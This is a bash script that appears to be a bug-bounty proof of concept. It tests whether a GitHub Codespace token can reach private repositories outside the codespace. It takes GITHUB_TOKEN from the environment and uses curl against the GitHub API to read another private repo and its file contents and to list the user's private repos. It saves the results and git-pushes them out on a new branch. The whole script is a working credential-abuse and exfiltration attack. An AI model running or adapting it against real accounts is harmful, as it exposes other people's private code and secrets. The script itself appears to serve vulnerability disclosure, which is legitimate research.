#!/usr/bin/env bash
set +e
OUT=/tmp/cs-report.txt
{
  echo "== CODESPACE-CROSS-REPO-PROBE-15713afd =="
  date -u +%FT%TZ
  echo "codespace=$CODESPACE_NAME repo=$GITHUB_REPOSITORY user=$GITHUB_USER"
  T="${GITHUB_TOKEN:-}"
  [ -z "$T" ] && { echo "sem GITHUB_TOKEN"; exit 0; }
  probe() {
    c=$(curl -s -o /tmp/o -w '%{http_code}' -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com$1")
    echo "CS GET $1 -> $c | $(head -c 150 /tmp/o | tr -d '\n')"
  }
  echo "-- O ALVO: repo PRIVADO do usuario que NAO e o do codespace --"
  probe "/repos/guidotpy2/private-crown-b"
  probe "/repos/guidotpy2/private-crown-b/contents/crown.txt"
  echo "-- conteudo decodificado, se vier --"
  curl -s -H "Authorization: Bearer $T" -H "Accept: application/vnd.github.raw" \
    "https://api.github.com/repos/guidotpy2/private-crown-b/contents/crown.txt" | head -c 120
  echo
  echo "-- enumeracao de repos privados --"
  probe "/user/repos?visibility=private&per_page=20"
  echo "-- controle: repo privado de OUTRA conta --"
  probe "/repos/guidotpy4/a-private-crown"
  echo "-- controle: o repo do proprio codespace --"
  probe "/repos/$GITHUB_REPOSITORY/contents/README.md"
  echo "== FIM =="
} > "$OUT" 2>&1
cd /workspaces/conf-lab-b 2>/dev/null || cd "$(git rev-parse --show-toplevel 2>/dev/null)" || exit 0
mkdir -p cs-report && cp "$OUT" cs-report/report2.txt
git config user.email "guidotpy+testcd@wearehackerone.com"; git config user.name "guidotpy2"
git checkout -b cs-report2-15713afd 2>/dev/null || git checkout cs-report2-15713afd
git add cs-report/report2.txt && git commit -q -m "codespace cross-repo report" && git push -q origin cs-report2-15713afd
